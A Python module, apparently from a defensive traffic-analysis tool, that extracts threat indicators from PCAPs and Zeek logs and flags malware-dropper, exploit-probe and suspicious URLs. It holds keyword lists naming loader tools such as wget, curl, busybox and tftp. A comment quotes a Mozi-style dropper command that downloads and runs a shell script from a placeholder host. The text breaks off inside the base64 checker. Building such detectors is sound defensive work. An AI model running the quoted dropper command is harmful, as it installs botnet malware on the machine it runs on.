"""
intel_extractor.py – Extract threat intelligence from PCAP raw bytes and Zeek logs.

Extracted IOC types
───────────────────
  • IP addresses  (public, deduped, optionally filtered RFC-1918)
  • Domain names  (from structured sources only — Zeek dns/http/ssl logs +
                   scapy DNS layer parsing. No regex over raw payloads.)
  • Full URLs     (reconstructed from HTTP method + host + URI; URL host
                   PSL-validated when discovered via raw-payload regex)
  • URL-encoded payloads  (decoded and captured)
  • Base64 blobs  (decoded, entropy-screened)
  • User-Agent strings
  • JA3 TLS fingerprints
"""

import base64
import binascii
import functools
import ipaddress
import json
import logging
import math
import re
from datetime import datetime, timezone
from pathlib import Path
from typing import Iterable, Optional
from urllib.parse import unquote_plus, urlparse

import tldextract


# ─── Compiled Patterns ────────────────────────────────────────────────────────

# Strict IPv4 – no leading zeros, nothing above 255
_IPv4 = re.compile(
    r"\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b"
)

# Rough IPv6 (colons + hex)
_IPv6 = re.compile(r"\b(?:[0-9a-fA-F]{1,4}:){2,7}[0-9a-fA-F]{1,4}\b")

# DNS label rules (RFC 1035 + IDNA): 1–63 chars, alnum or hyphen,
# no leading/trailing hyphen.
_LABEL_RE = re.compile(r"^(?!-)[A-Za-z0-9\-]{1,63}(?<!-)$")

# A single TLDExtract instance is reused for every validation call.
# `suffix_list_urls=()` forces fully-offline operation — only the PSL
# snapshot bundled with tldextract is consulted, no network fetch.
_TLD_EXTRACTOR = tldextract.TLDExtract(suffix_list_urls=(), cache_dir=None)

# URL – http/https/ftp
_URL = re.compile(
    r"https?://[^\s\"'<>]{4,512}|ftp://[^\s\"'<>]{4,256}",
    re.IGNORECASE,
)

# URL-encoded sequences  (%XX) appearing in meaningful density
_URL_ENCODED = re.compile(r"(?:%[0-9A-Fa-f]{2}){2,}")

# ─── URL threat classification ──────────────────────────────────────────────
# IoT/Linux malware-dropper indicators: botnet family names, the shell tooling
# a loader stages with (wget/curl/tftp/busybox/chmod), the directories payloads
# land in (/tmp/, /bin/, /bins/), and CPU-architecture binary suffixes
# (arm/mips/mpsl/x86 — Mirai-style "one binary per arch" downloads).
_URL_MALWARE_KEYWORDS = (
    "mozi", "mirai", "gafgyt", "chernobyl",
    "/bin/", "/bins/", "/tmp/",
    "chmod", "wget", "curl", "busybox", "tftp",
    "sh+", "sh%20",
    "mips", "mpsl", "arm", "x86",
)
# Shell-script loader endpoints that have no distinctive keyword: a path
# ending in `/sh` (the bare loader, e.g. https://1.2.3.4/sh) or any `.sh`
# script (mozi.sh, bins.sh). Matched by regex rather than substring so we
# don't flag `shop`, `refresh`, `.shtml`, etc. The trailing class anchors
# the match to a real path/query boundary.
_URL_MALWARE_REGEX = (
    re.compile(r"/sh(?:[?#;&|]|$)", re.IGNORECASE),       # /sh loader endpoint
    re.compile(r"\.sh(?:[?#;&|/]|$)", re.IGNORECASE),     # .sh shell script
    # Downloaded executable/payload (Mssqlb.bin, x.exe, mirai.elf, evil.dll).
    # Anchored so it won't fire on `cabinet`/`.binary`/`self`.
    re.compile(r"\.(?:bin|exe|elf|dll)(?:[?#;&|/]|$)", re.IGNORECASE),
)
# Probes against known-vulnerable device endpoints (router/CPE/CGI surfaces).
_URL_EXPLOIT_TARGETS = (
    "/cgi-bin/", "/admin/login.asp", "/boaform/", "/hnap1/", "/rom-0",
)

# ── "suspicious" tier (lower severity than malware/exploit) ──────────────────
# Not droppers or exploits, but abuse-associated: DGA/gibberish domains, parked
# / expired-domain redirects, abuse-heavy TLDs, and scam lures. The three lists
# below are deliberately EDITABLE knobs — add entries as new patterns surface.
#
# High-abuse TLDs that rarely carry legitimate traffic to a honeypot. This is
# the most aggressive lever (it flags ANY domain on the TLD, e.g. abc.xyz) —
# trim it if it's too broad for your traffic.
_SUSPICIOUS_TLDS = {
    "biz", "top", "xyz", "gq", "tk", "ml", "cf", "ga",
    "work", "click", "link", "rest", "country", "kim",
}
# Scam/spam keyword substrings — for readable domains a structural heuristic
# can't catch (survey-smiles.com). Add new lures here.
_SUSPICIOUS_KEYWORDS = (
    "survey", "free-gift", "giftcard", "gift-card", "prize",
    "claim-reward", "you-won", "winner",
)
# Known domain-parking / expired-domain landing hosts.
_PARKING_HOSTS = (
    "rsocdomains.com", "sedoparking.com", "parkingcrew.net",
    "above.com", "bodis.com", "dan.com",
)
# Parked/expired landing path carrying a redirect-target param: /expired?d=…
_PARKING_PATH_RE = re.compile(
    r"/(?:expired|parked|parking)\b[^#]*[?&]d=", re.IGNORECASE
)
_VOWELS = set("aeiou")


def _longest_consonant_run(label: str) -> int:
    run = best = 0
    for ch in label:
        if ch.isalpha() and ch not in _VOWELS:   # 'y' counts as a consonant
            run += 1
            best = max(best, run)
        else:
            run = 0
    return best


def _looks_dga(label: str) -> bool:
    """True when a domain label looks algorithmically generated — a very long
    consonant run, or a long run paired with a vowel-starved label. Tuned
    conservatively: brandable names (netflix, spotify, github) stay clean,
    while anpmnmxo / gytujflc trip it."""
    if len(label) < 7 or not label.isalpha():
        return False
    ratio = sum(1 for c in label if c in _VOWELS) / len(label)
    run = _longest_consonant_run(label)
    return run >= 5 or (run >= 4 and ratio <= 0.25)


def _classify_suspicious(url: str, low: str) -> list:
    """Return the list of 'suspicious'-tier signals matched in *url* (empty if
    none): abuse TLD, DGA domain, parking host/path, scam keyword."""
    hits = []
    try:
        host = (urlparse(url).hostname or "").lower()
    except ValueError:
        host = ""
    if host:
        ext = _TLD_EXTRACTOR(host)
        tld = (ext.suffix or "").rsplit(".", 1)[-1]
        if tld in _SUSPICIOUS_TLDS:
            hits.append(f".{tld}")
        if _looks_dga(ext.domain or ""):
            hits.append("dga-domain")
        if any(host == p or host.endswith("." + p) for p in _PARKING_HOSTS):
            hits.append("parking")
    if "parking" not in hits and _PARKING_PATH_RE.search(url):
        hits.append("parking")
    hits += [k for k in _SUSPICIOUS_KEYWORDS if k in low]
    return list(dict.fromkeys(hits))   # dedupe, preserve order


def classify_url(url: str) -> Optional[dict]:
    """Flag a URL as a malware-dropper, exploit-probe, or suspicious indicator.

    Returns ``{"category": "malware"|"exploit"|"suspicious", "matched": [...]}``
    when one or more indicators are present, else ``None``. Malware/exploit
    indicators are mostly case-insensitive substring tests against the whole
    URL (catching path components like ``/bins/`` and inline shell payloads),
    with shell-script and executable endpoints matched by anchored regex. The
    ``suspicious`` tier adds heuristics — DGA/gibberish domains, parking/expired
    redirects, abuse TLDs, scam keywords. Severity ranks
    malware > exploit > suspicious; the highest hit wins ``category`` while
    ``matched`` records every signal that fired.
    """
    if not url:
        return None
    low = url.lower()
    mal = [k for k in _URL_MALWARE_KEYWORDS if k in low]
    mal += [m.group(0) for r in _URL_MALWARE_REGEX
            for m in [r.search(url)] if m]
    exp = [k for k in _URL_EXPLOIT_TARGETS if k in low]
    susp = _classify_suspicious(url, low)
    if not mal and not exp and not susp:
        return None
    category = "malware" if mal else "exploit" if exp else "suspicious"
    return {
        "category": category,
        "matched": mal + exp + susp,
    }


# Base64 alphabet chunks (min 40 chars to cut noise)
_BASE64 = re.compile(r"[A-Za-z0-9+/]{40,}={0,2}")

# User-Agent from raw HTTP
_UA = re.compile(r"User-Agent:\s*(.+?)(?:\r?\n)", re.IGNORECASE)

# Cached base64 regex patterns keyed by minimum length
_BASE64_DYNAMIC: dict[int, re.Pattern] = {}

# RFC-1918 + loopback + link-local
_PRIVATE_NETS = [
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("169.254.0.0/16"),
    ipaddress.ip_network("::1/128"),
    ipaddress.ip_network("fc00::/7"),
]


# ─── Helpers ──────────────────────────────────────────────────────────────────

def _is_private(ip_str: str) -> bool:
    try:
        addr = ipaddress.ip_address(ip_str)
        return any(addr in net for net in _PRIVATE_NETS)
    except ValueError:
        return False


@functools.lru_cache(maxsize=20_000)
def _validate_domain(candidate: str) -> Optional[str]:
    """Return a canonical FQDN if *candidate* is a real registered domain
    according to the Public Suffix List, else None.

    Rejects file names (file.exe, setup.dll, data.txt), package paths
    (org.apache.kafka), bare IPs, and anything whose final label is not
    a known public suffix.

    Memoised because every busy PCAP exercises the same handful of names
    repeatedly (DNS queries, HTTP Host headers, SNI, repeated raw-payload
    matches). The PSL traversal inside ``_TLD_EXTRACTOR(...)`` is the
    expensive part — caching collapses thousands of lookups per PCAP to
    a few hundred. ``lru_cache`` is thread-safe under CPython, so the
    Stage-1 worker threads can share the table without contention.
    """
    if not candidate or not isinstance(candidate, str):
        return None

    cand = candidate.strip().rstrip(".").lower()
    if not cand:
        return None

    # Strip a trailing :port (example.com:8080 → example.com).
    # IPv6 literals would have multiple colons and will fail PSL anyway.
    if cand.count(":") == 1:
        cand = cand.split(":", 1)[0]

    # Quick structural rejects before paying for tldextract.
    if len(cand) > 253 or "." not in cand:
        return None
    if any(ch in cand for ch in (" ", "/", "\\", "@", "?", "#", "*")):
        return None

    # Bare IPs are not domains.
    try:
        ipaddress.ip_address(cand)
        return None
    except ValueError:
        pass

    labels = cand.split(".")
    if any(not _LABEL_RE.match(lbl) for lbl in labels):
        return None

    extracted = _TLD_EXTRACTOR(cand)
    # `suffix` is empty when the trailing label is not in the PSL
    # (e.g. .exe, .dll, .txt, .apache). `domain` is empty for a bare TLD.
    if not extracted.suffix or not extracted.domain:
        return None

    if extracted.subdomain:
        return f"{extracted.subdomain}.{extracted.domain}.{extracted.suffix}"
    return f"{extracted.domain}.{extracted.suffix}"


def _shannon_entropy(data: bytes) -> float:
    """Return Shannon entropy (0–8) for *data*."""
    if not data:
        return 0.0
    counts = [0] * 256
    for b in data:
        counts[b] += 1
    n = len(data)
    entropy = 0.0
    for c in counts:
        if c:
            p = c / n
            entropy -= p * math.log2(p)
    return entropy


def _try_decode_base64(match: str) -> Optional[bytes]:
    """Attempt to base64-decode *match*, padding as needed."""
    padded = match + "=" * (-len(match) % 4)
    try:
        decoded = base64.b64decode(padded)
        # Must decode to something that looks meaningful (printable or binary)
        return decoded
    except (binascii.Error, ValueError):
        return None


# ─── Main Extractor ───────────────────────────────────────────────────────────

class IntelExtractor:
    """
    Extracts IOCs from:
      1. Raw PCAP payload bytes  (via scapy)
      2. Zeek parsed log dicts   (pre-parsed)
    """

    def __init__(self, config: dict, logger: logging.Logger):
        self.cfg = config.get("intel", {})
        self.log = logger.getChild("Intel")
        self.filter_private = self.cfg.get("private_ip_filter", True)
        self.min_b64_len = self.cfg.get("min_base64_len", 40)
        # Per-list caps — see config.py defaults. Each cap is checked at
        # add-time so once we hit the bound we stop allocating new
        # records (existing entries can still increment counts).
        self.max_urls       = int(self.cfg.get("max_urls", 5000))
        self.max_b64        = int(self.cfg.get("max_base64_blobs", 2000))
        self.max_urlenc     = int(self.cfg.get("max_url_encoded", 2000))
        self.max_smtp       = int(self.cfg.get("max_smtp", 1000))
        self.max_user_agents = int(self.cfg.get("max_user_agents", 2000))
        self.max_ja3        = int(self.cfg.get("max_ja3", 500))
        self.max_ips        = int(self.cfg.get("max_ips", 50_000))
        self.max_domains    = int(self.cfg.get("max_domains", 20_000))

    # ─── Public API ───────────────────────────────────────────────────────────

    @staticmethod
    def _empty_intel() -> dict:
        """A fresh intel dict with mutable set/list fields. Lists/sets are
        converted via :meth:`_finalize` before the dict leaves this module.

        ``_truncated`` accumulates which fields hit their per-list cap; it
        is renamed to ``truncated`` in :meth:`_finalize` and surfaced in
        the final intel dict so the dashboard can show a "results
        truncated" badge.
        """
        return {
            "ips":           set(),
            "domains":       set(),
            # urls is a {url_str: record_dict} map during build so that each
            # URL carries its source, packet meta, and a payload window. The
            # dict collapses to a list of records in _finalize.
            "urls":          {},
            "url_encoded":   [],
            "base64_blobs":  [],
            "user_agents":   set(),
            "ja3":           set(),
            "http_requests": [],
            "dns_queries":   [],
            "smtp":          [],
            "_truncated":    {},
        }

    def _finalize(self, intel: dict) -> dict:
        """Convert sets/dicts → JSON-serialisable lists, applying per-set
        caps so report.json size has a hard ceiling even on adversarial
        traffic. Lists with large per-record cost (urls / base64_blobs /
        url_encoded / smtp) are bounded at add-time; the simple sets
        below are bounded here because their dedup makes runaway memory
        growth unlikely in practice."""
        set_caps = {
            "ips":         self.max_ips,
            "domains":     self.max_domains,
            "user_agents": self.max_user_agents,
            "ja3":         self.max_ja3,
        }
        for k, cap in set_caps.items():
            v = intel.get(k)
            if isinstance(v, set):
                if len(v) > cap:
                    intel.setdefault("_truncated", {})[k] = cap
                    intel[k] = list(v)[:cap]
                else:
                    intel[k] = list(v)
        urls = intel.get("urls")
        if isinstance(urls, dict):
            intel["urls"] = list(urls.values())
        elif isinstance(urls, set):
            # Legacy state — bare URL strings, no context available.
            intel["urls"] = [{"url": u, "source": "unknown", "count": 1}
                             for u in urls]
        # Promote the running ``_truncated`` map to a stable top-level
        # key so report.json carries the flag in a predictable place.
        intel["truncated"] = intel.pop("_truncated", {}) or {}
        return intel

    def scan_pcap_raw(self, pcap: Path) -> dict:
        """Phase A — read the PCAP with scapy only. Safe to run in parallel
        with Suricata and Zeek because scapy does not depend on either tool's
        output. Returns a partial intel dict to be merged with Zeek results
        in :meth:`extract_from_zeek`."""
        self.log.info("  ├─ [Intel] (raw) scanning PCAP payloads …")
        intel = self._empty_intel()
        self._from_pcap(pcap, intel)
        return intel

    def extract_from_zeek(self, zeek_logs: dict, raw_intel: dict | None = None,
                          out_dir: Path | None = None) -> dict:
        """Phase B — merge Zeek log records into whatever scapy produced in
        Phase A. If *raw_intel* is None (legacy single-shot call) we start
        from an empty dict."""
        try:
            if out_dir:
                out_dir.mkdir(parents=True, exist_ok=True)
            self.log.info("  ├─ [Intel] Extracting IOCs …")

            intel = raw_intel if raw_intel is not None else self._empty_intel()

            # Restore set/dict-typed fields if caller handed us a finalised
            # dict (e.g. deserialised) — keeps the merge logic simple.
            for k in ("ips", "domains", "user_agents", "ja3"):
                if isinstance(intel.get(k), list):
                    intel[k] = set(intel[k])
            urls = intel.get("urls")
            if isinstance(urls, list):
                intel["urls"] = {
                    r["url"]: r for r in urls
                    if isinstance(r, dict) and r.get("url")
                }
            elif isinstance(urls, set):
                intel["urls"] = {
                    u: {"url": u, "source": "unknown", "count": 1}
                    for u in urls
                }
            elif urls is None:
                intel["urls"] = {}

            self.log.debug("  │   Zeek log keys: %s", list(zeek_logs.keys()))

            conn_rows = zeek_logs.get("conn.log", [])
            http_rows = zeek_logs.get("http.log", [])
            dns_rows  = zeek_logs.get("dns.log", [])
            ssl_rows  = zeek_logs.get("ssl.log", [])
            smtp_rows = zeek_logs.get("smtp.log", [])

            self.log.info("  │   Parsing conn logs: %d rows", len(conn_rows))
            self.log.info("  │   Parsing HTTP logs: %d rows", len(http_rows))
            self.log.info("  │   Parsing DNS logs:  %d rows", len(dns_rows))

            if conn_rows: self._zeek_conn(conn_rows, intel)
            if http_rows: self._zeek_http(http_rows, intel)
            if dns_rows:  self._zeek_dns(dns_rows, intel)
            if ssl_rows:  self._zeek_ssl(ssl_rows, intel)
            if smtp_rows: self._zeek_smtp(smtp_rows, intel)

            self._finalize(intel)
            self.log.info("  │   Domains extracted: %d", len(intel["domains"]))
            self.log.info("  │   Base64 blobs: %d",    len(intel["base64_blobs"]))
            return intel

        except Exception as e:
            self.log.error("[IntelExtractor] Failed: %s", e, exc_info=True)
            return {
                "ips": [], "domains": [], "urls": [], "url_encoded": [],
                "base64_blobs": [], "user_agents": [], "ja3": [],
                "http_requests": [], "dns_queries": [], "smtp": [],
                "truncated": {},
            }

    def extract(self, pcap: Path, zeek_logs: dict, out_dir: Path) -> dict:
        """Legacy single-shot API: run scapy first, then merge zeek logs.
        Kept so external callers still work; the pipeline now prefers the
        split scan_pcap_raw + extract_from_zeek calls to overlap with Zeek."""
        raw = self.scan_pcap_raw(pcap)
        return self.extract_from_zeek(zeek_logs, raw_intel=raw, out_dir=out_dir)
    # ─── Zeek-based extraction ────────────────────────────────────────────────

    def _zeek_conn(self, rows: list[dict], intel: dict):
        for r in rows:
            for field in ("id.orig_h", "id.resp_h"):
                ip = r.get(field)
                if ip and self._keep_ip(ip):
                    intel["ips"].add(ip)


    def _zeek_dns(self, rows: list[dict], intel: dict):
        for r in rows:
            q = r.get("query")
            domain = _validate_domain(q) if isinstance(q, str) else None
            if domain:
                intel["domains"].add(domain)

            answers = r.get("answers")
            if answers:
                if isinstance(answers, list):
                    for a in answers:
                        for ip in _IPv4.findall(str(a)):
                            if self._keep_ip(ip):
                                intel["ips"].add(ip)

    def _zeek_http(self, rows: list[dict], intel: dict):
        for r in rows:
            host = (r.get("host") or "").strip()
            uri  = r.get("uri") or ""

            if not host or host == "None":
                match = re.search(r"([a-zA-Z0-9.-]+\.[a-zA-Z]{2,})", uri)
                if match:
                    host = match.group(1)

            domain = _validate_domain(host) if host else None
            if domain:
                intel["domains"].add(domain)

                scheme = "https" if str(r.get("resp_p")) in ("443", "8443") else "http"
                url = f"{scheme}://{domain}{uri}"
                self._add_url(
                    url, intel, source="zeek_http",
                    src_ip=r.get("id.orig_h"),
                    dst_ip=r.get("id.resp_h"),
                    ts=self._normalize_ts(r.get("ts")),
                    method=r.get("method"),
                    user_agent=r.get("user_agent"),
                    referrer=r.get("referrer"),
                    req_len=r.get("request_body_len"),
                    resp_len=r.get("response_body_len"),
                    status=r.get("status_code"),
                )

            ua = r.get("user_agent")
            if ua:
                intel["user_agents"].add(ua)



    def _zeek_ssl(self, rows: list[dict], intel: dict):
        for r in rows:
            sni = r.get("server_name")
            domain = _validate_domain(sni) if sni else None
            if domain:
                intel["domains"].add(domain)
            ja3 = r.get("ja3")
            if ja3:
                intel["ja3"].add(ja3)

    def _zeek_smtp(self, rows: list[dict], intel: dict):
        bucket = intel["smtp"]
        for r in rows:
            if len(bucket) >= self.max_smtp:
                intel.setdefault("_truncated", {})["smtp"] = self.max_smtp
                break
            bucket.append({
                "from":    r.get("mailfrom"),
                "to":      r.get("rcptto"),
                "subject": r.get("subject"),
            })

    # ─── Raw PCAP extraction ──────────────────────────────────────────────────

    def _from_pcap(self, pcap: Path, intel: dict):
        """Raw-PCAP IOC extraction. Uses the fast dpkt path first —
        scapy's per-packet dissection was ~80% of the pipeline's analysis
        wall-time — and falls back to the scapy implementation on any
        dpkt error so IOC coverage never silently degrades."""
        try:
            if self._from_pcap_dpkt(pcap, intel):
                return
        except Exception as e:                                   # noqa: BLE001
            self.log.debug("  │   dpkt raw scan failed (%s) — scapy fallback", e)
        self._from_pcap_scapy(pcap, intel)

    def _from_pcap_dpkt(self, pcap: Path, intel: dict) -> bool:
        """Fast path: parse the PCAP with dpkt (C-backed) instead of
        scapy. Same outputs — IPs, DNS-derived domains/answers, and raw
        TCP/UDP payload mining — at roughly 10× the speed."""
        import socket
        import dpkt

        def _ipstr(raw: bytes, v6: bool):
            try:
                return socket.inet_ntop(
                    socket.AF_INET6 if v6 else socket.AF_INET, raw)
            except (ValueError, OSError):
                return None

        with open(pcap, "rb") as f:
            magic = f.read(4)
            f.seek(0)
            reader = (dpkt.pcapng.Reader(f) if magic == b"\x0a\x0d\x0d\x0a"
                      else dpkt.pcap.Reader(f))
            dl = reader.datalink()
            for ts, buf in reader:
                try:
                    ip = self._dpkt_ip(buf, dl)
                except Exception:                                # noqa: BLE001
                    continue
                if ip is None:
                    continue
                v6 = ip.__class__.__name__ == "IP6"
                src = _ipstr(ip.src, v6)
                dst = _ipstr(ip.dst, v6)
                if src and self._keep_ip(src):
                    intel["ips"].add(src)
                if dst and self._keep_ip(dst):
                    intel["ips"].add(dst)

                l4 = getattr(ip, "data", b"")
                payload = getattr(l4, "data", b"")
                if not isinstance(payload, (bytes, bytearray)):
                    payload = b""
                sport = getattr(l4, "sport", None)
                dport = getattr(l4, "dport", None)
                # DNS over UDP/53 — structured extraction (cheap with dpkt),
                # redundant with Zeek dns.log for captures Zeek missed.
                if payload and l4.__class__.__name__ == "UDP" and \
                        (sport == 53 or dport == 53):
                    try:
                        self._mine_dns_dpkt(dpkt.dns.DNS(bytes(payload)), intel)
                    except Exception:                            # noqa: BLE001
                        pass
                elif len(payload) >= 20:
                    self._mine_payload(
                        bytes(payload), intel, src_ip=src, dst_ip=dst,
                        ts=self._normalize_ts(ts),
                    )
        return True

    def _dpkt_ip(self, buf, dl):
        """Peel the link layer (by libpcap DLT) down to the dpkt IP/IP6
        object, or None for non-IP frames."""
        import dpkt
        if dl == 1:                       # DLT_EN10MB (Ethernet)
            obj = dpkt.ethernet.Ethernet(buf).data
        elif dl == 113:                   # DLT_LINUX_SLL
            obj = dpkt.sll.SLL(buf).data
        elif dl in (12, 14, 101):         # DLT_RAW (bare IP)
            v = (buf[0] >> 4) if buf else 0
            obj = (dpkt.ip.IP(buf) if v == 4
                   else dpkt.ip6.IP6(buf) if v == 6 else None)
        elif dl == 0:                     # DLT_NULL / loopback
            obj = dpkt.loopback.Loopback(buf).data
        else:                             # best effort
            obj = dpkt.ethernet.Ethernet(buf).data
        if obj is not None and obj.__class__.__name__ == "Dot1Q":
            obj = getattr(obj, "data", None)   # peel a VLAN tag
        if isinstance(obj, (dpkt.ip.IP, dpkt.ip6.IP6)):
            return obj
        return None

    def _mine_dns_dpkt(self, dns, intel: dict) -> None:
        """Domains + answer IPs from a dpkt-parsed DNS message."""
        import socket
        import dpkt
        for q in (getattr(dns, "qd", None) or []):
            self._add_dns_name(getattr(q, "name", None), intel)
        for sect in ("an", "ns", "ar"):
            for rr in (getattr(dns, sect, None) or []):
                self._add_dns_name(getattr(rr, "name", None), intel)
                t = getattr(rr, "type", None)
                try:
                    if t == dpkt.dns.DNS_A and getattr(rr, "ip", None):
                        ip = socket.inet_ntop(socket.AF_INET, rr.ip)
                        if self._keep_ip(ip):
                            intel["ips"].add(ip)
                    elif t == dpkt.dns.DNS_AAAA and getattr(rr, "ip6", None):
                        ip = socket.inet_ntop(socket.AF_INET6, rr.ip6)
                        if self._keep_ip(ip):
                            intel["ips"].add(ip)
                    elif t == dpkt.dns.DNS_CNAME:
                        self._add_dns_name(getattr(rr, "cname", None), intel)
                    elif t == dpkt.dns.DNS_NS:
                        self._add_dns_name(getattr(rr, "nsname", None), intel)
                    elif t == dpkt.dns.DNS_PTR:
                        self._add_dns_name(getattr(rr, "ptrname", None), intel)
                except Exception:                                # noqa: BLE001
                    pass

    def _from_pcap_scapy(self, pcap: Path, intel: dict):
        try:
            from scapy.all import PcapReader, Raw, IP, IPv6
            from scapy.layers.dns import DNS
        except ImportError as e:
            self.log.error(
                "  │   scapy not available (%s) — raw PCAP extraction disabled. "
                "Run: pip install scapy", e,
            )
            return

        try:
            with PcapReader(str(pcap)) as reader:
                for pkt in reader:
                    if pkt.haslayer(IP):
                        for field in (pkt[IP].src, pkt[IP].dst):
                            if self._keep_ip(field):
                                intel["ips"].add(field)

                    if pkt.haslayer(IPv6):
                        for field in (pkt[IPv6].src, pkt[IPv6].dst):
                            if self._keep_ip(field):
                                intel["ips"].add(field)

                    # DNS via scapy's parser — structured source, no regex.
                    # Provides redundancy with Zeek dns.log and covers
                    # captures where Zeek isn't available.
                    if pkt.haslayer(DNS):
                        self._mine_dns_layer(pkt[DNS], intel)

                    if pkt.haslayer(Raw):
                        payload: bytes = pkt[Raw].load
                        if len(payload) < 20:
                            continue
                        src_ip = dst_ip = None
                        if pkt.haslayer(IP):
                            src_ip, dst_ip = pkt[IP].src, pkt[IP].dst
                        elif pkt.haslayer(IPv6):
                            src_ip, dst_ip = pkt[IPv6].src, pkt[IPv6].dst
                        ts_iso = self._normalize_ts(getattr(pkt, "time", None))
                        self._mine_payload(
                            payload, intel,
                            src_ip=src_ip, dst_ip=dst_ip, ts=ts_iso,
                        )
        except (OSError, ValueError) as e:
            self.log.warning("  │   PCAP read error for %s: %s", pcap, e)

    # ─── Scapy DNS layer extraction ───────────────────────────────────────────

    @staticmethod
    def _walk_dns_records(head) -> Iterable:
        """Yield each record in a scapy DNS section (qd/an/ns/ar).

        Newer scapy stores sections as a list (``_list``); older versions
        chain records via ``.payload``. Handle both."""
        if not head:
            return
        if isinstance(head, list):
            for r in head:
                yield r
            return
        cur = head
        while cur is not None:
            cls_name = cur.__class__.__name__
            if cls_name in ("NoPayload", "Padding", "Raw"):
                return
            if not cls_name.startswith("DNS"):
                return
            yield cur
            cur = getattr(cur, "payload", None)

    def _mine_dns_layer(self, dns_pkt, intel: dict) -> None:
        """Extract domains and answer-side IPs from a parsed DNS packet."""
        # Question section — qname is the domain being looked up
        for q in self._walk_dns_records(getattr(dns_pkt, "qd", None)):
            self._add_dns_name(getattr(q, "qname", None), intel)

        # Answer / authority / additional sections
        for section in ("an", "ns", "ar"):
            for r in self._walk_dns_records(getattr(dns_pkt, section, None)):
                self._add_dns_name(getattr(r, "rrname", None), intel)
                rtype = getattr(r, "type", None)
                rdata = getattr(r, "rdata", None)
                if rtype in (1, 28):  # A / AAAA → IP
                    if isinstance(rdata, str) and self._keep_ip(rdata):
                        intel["ips"].add(rdata)
                elif rtype in (2, 5, 12):  # NS / CNAME / PTR → domain
                    self._add_dns_name(rdata, intel)

    def _add_dns_name(self, raw, intel: dict) -> None:
        if not raw:
            return
        try:
            name = raw.decode("utf-8", errors="ignore") if isinstance(raw, bytes) else str(raw)
        except Exception:
            return
        domain = _validate_domain(name)
        if domain:
            intel["domains"].add(domain)


    def _mine_payload(self, payload: bytes, intel: dict,
                      src_ip: Optional[str] = None,
                      dst_ip: Optional[str] = None,
                      ts: Optional[str] = None) -> None:
        try:
            if len(payload) > 2000:
                return  # skip huge payloads (very expensive)
            text = payload.decode("utf-8", errors="ignore")
        except Exception:
            return

        # IPs in payload
        for ip in _IPv4.findall(text):
            if self._keep_ip(ip):
                intel["ips"].add(ip)

        # URLs — keep the URL itself only when its host is a real IP, or a
        # PSL-valid domain with enough structure. For each kept URL we also
        # capture a printable window (~256 bytes either side) of the source
        # payload so analysts can see context like
        #   `wget http://x.x.x.x/Mozi.sh; chmod +x Mozi.sh; ./Mozi.sh`
        # downstream of the dashboard.
        for m in _URL.finditer(text):
            url = m.group(0).rstrip(";,.)\"']}>")
            if not self._url_host_keep(url):
                continue
            window = self._payload_window(payload, url)
            self._add_url(
                url, intel, source="raw_payload",
                src_ip=src_ip, dst_ip=dst_ip, ts=ts,
                payload=window,
            )
            # Also check URL-encoded sequences inside URLs
            self._check_url_encoded(url, intel)

        # Base64
        if self.cfg.get("extract_base64", True):
            self._check_base64(text, intel)

        # User-Agent from raw HTTP
        for ua in _UA.findall(text):
            intel["user_agents"].add(ua.strip())

    # ─── URL record helpers ───────────────────────────────────────────────────

    def _add_url(self, url: str, intel: dict, *, source: str, **fields) -> None:
        """Add or update the record for *url* in intel["urls"]. Dedupes by
        URL string; subsequent occurrences increment ``count`` but keep the
        first-seen context (src/dst/ts/payload/HTTP metadata).

        Once ``urls`` reaches ``self.max_urls`` distinct entries, new URLs
        are dropped (existing entries can still increment count) and the
        ``_truncated`` flag is set so the dashboard can warn the analyst
        that the listing is incomplete.
        """
        urls = intel.get("urls")
        if not isinstance(urls, dict):
            urls = {}
            intel["urls"] = urls
        rec = urls.get(url)
        if rec is None:
            if len(urls) >= self.max_urls:
                intel.setdefault("_truncated", {})["urls"] = self.max_urls
                return
            rec = {"url": url, "source": source, "count": 0}
            threat = classify_url(url)
            if threat:
                rec["threat"] = threat
            for k, v in fields.items():
                if v not in (None, ""):
                    rec[k] = v
            urls[url] = rec
        rec["count"] += 1

    @staticmethod
    def _payload_window(payload: bytes, url: str, ctx: int = 256) -> str:
        """Return a printable text window around *url* in *payload*."""
        url_bytes = url.encode("utf-8", errors="ignore")
        idx = payload.find(url_bytes)
        if idx < 0:
            window = payload[: 2 * ctx + len(url_bytes)]
        else:
            start = max(0, idx - ctx)
            end = min(len(payload), idx + len(url_bytes) + ctx)
            window = payload[start:end]
        return "".join(
            chr(b) if (0x20 <= b < 0x7F) or b in (0x09, 0x0A, 0x0D) else "."
            for b in window
        )

    @staticmethod
    def _normalize_ts(ts) -> Optional[str]:
        """Normalize a Zeek/scapy timestamp (epoch float, ISO string, or
        EpochTime decimal) to an ISO-8601 UTC string."""
        if ts is None or ts == "":
            return None
        if isinstance(ts, str):
            return ts
        try:
            return datetime.fromtimestamp(float(ts), tz=timezone.utc).isoformat()
        except (ValueError, TypeError):
            return str(ts)

    def _url_host_keep(self, url: str) -> bool:
        """Allow URL only when its host is a real IP, or a PSL-valid domain
        with enough structure to plausibly be a real one. The structural
        check guards the raw-payload regex path — PSL alone accepts
        single-char-SLD ccTLD hits like `j.aq` that are byte noise."""
        try:
            host = urlparse(url).hostname
        except ValueError:
            return False
        if not host:
            return False
        try:
            ipaddress.ip_address(host)
            return True
        except ValueError:
            pass
        domain = _validate_domain(host)
        if not domain:
            return False
        extracted = _TLD_EXTRACTOR(domain)
        # Keep if SLD is ≥3 chars (gmail.com, foo.io) or there's a real
        # subdomain (a.b.io, mail.google.com). Drops j.aq / k.no / 0.bf.
        return len(extracted.domain) >= 3 or bool(extracted.subdomain)

    # ─── IOC sub-extractors ───────────────────────────────────────────────────

    def _check_url_encoded(self, text: str, intel: dict):
        if not self.cfg.get("extract_url_encoded", True):
            return
        bucket = intel["url_encoded"]
        for m in _URL_ENCODED.finditer(text):
            if len(bucket) >= self.max_urlenc:
                intel.setdefault("_truncated", {})["url_encoded"] = self.max_urlenc
                return
            raw = m.group(0)
            try:
                decoded = unquote_plus(raw)
                if decoded != raw:   # something actually changed
                    bucket.append({
                        "raw":     raw,
                        "decoded": decoded,
                    })
            except Exception:
                pass


    def _check_base64(self, text: str, intel: dict):
        bucket = intel["base64_blobs"]
